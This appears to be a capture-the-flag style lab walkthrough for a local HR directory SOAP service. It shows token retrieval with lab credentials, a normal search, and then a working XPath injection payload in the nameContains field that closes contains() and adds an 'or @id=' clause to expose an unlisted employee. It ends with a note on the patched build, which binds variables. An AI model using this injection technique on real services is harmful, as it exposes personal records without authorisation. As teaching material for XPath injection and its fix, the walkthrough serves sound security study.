# SOAP-01 · HR directory SOAP service: an envelope built from the WSDL

**Goal:** make FindEmployees return the leaver Samuel Adeyemi (E0868).
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0. **API:** SOAP, `http://127.0.0.1:8780/soap/HRDirectory`.

1. Get an API token, and read the WSDL:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```bash
   curl -s http://127.0.0.1:8780/soap/HRDirectory?wsdl
   ```

   `FindEmployees` takes `departmentCode` and `nameContains` in the namespace `urn:nexacorp:hr:2023` (qualified
   elements); its SOAPAction is `urn:nexacorp:hr:2023#FindEmployees`.
2. Search Engineering. Save the envelope below as `find.xml`:

   ```http
   POST /soap/HRDirectory HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:hr:2023#FindEmployees"

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:hr="urn:nexacorp:hr:2023">
     <soap:Body>
       <hr:FindEmployees>
         <hr:departmentCode>ENG</hr:departmentCode>
         <hr:nameContains>a</hr:nameContains>
       </hr:FindEmployees>
     </soap:Body>
   </soap:Envelope>
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: text/xml; charset=utf-8' -H 'SOAPAction: "urn:nexacorp:hr:2023#FindEmployees"' --data-binary @find.xml http://127.0.0.1:8780/soap/HRDirectory
   ```

   Listed engineers come back; Samuel Adeyemi, a leaver, does not.
3. A quote in `nameContains` gives a Server fault ("The directory search could not be completed."): the value is
   part of the query
   `/directory/employee[@listed='true' and department/@ref='{departmentCode}' and contains(name/display,'{nameContains}')]`.
4. Close `contains()` and add an alternative that `and` cannot hold back:

   ```http
   POST /soap/HRDirectory HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:hr:2023#FindEmployees"

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:hr="urn:nexacorp:hr:2023">
     <soap:Body>
       <hr:FindEmployees>
         <hr:departmentCode>ENG</hr:departmentCode>
         <hr:nameContains>zz') or @id='E0868' or contains(name/display,'zz</hr:nameContains>
       </hr:FindEmployees>
     </soap:Body>
   </soap:Envelope>
   ```

   The predicate reads `(listed and ENG and contains(…,'zz')) or @id='E0868' or contains(…,'zz')`, so the response
   holds Samuel Adeyemi. The lab is solved.
5. The patched build accepts only the 14 department codes and binds `$d` and `$n`: the same request returns no one.
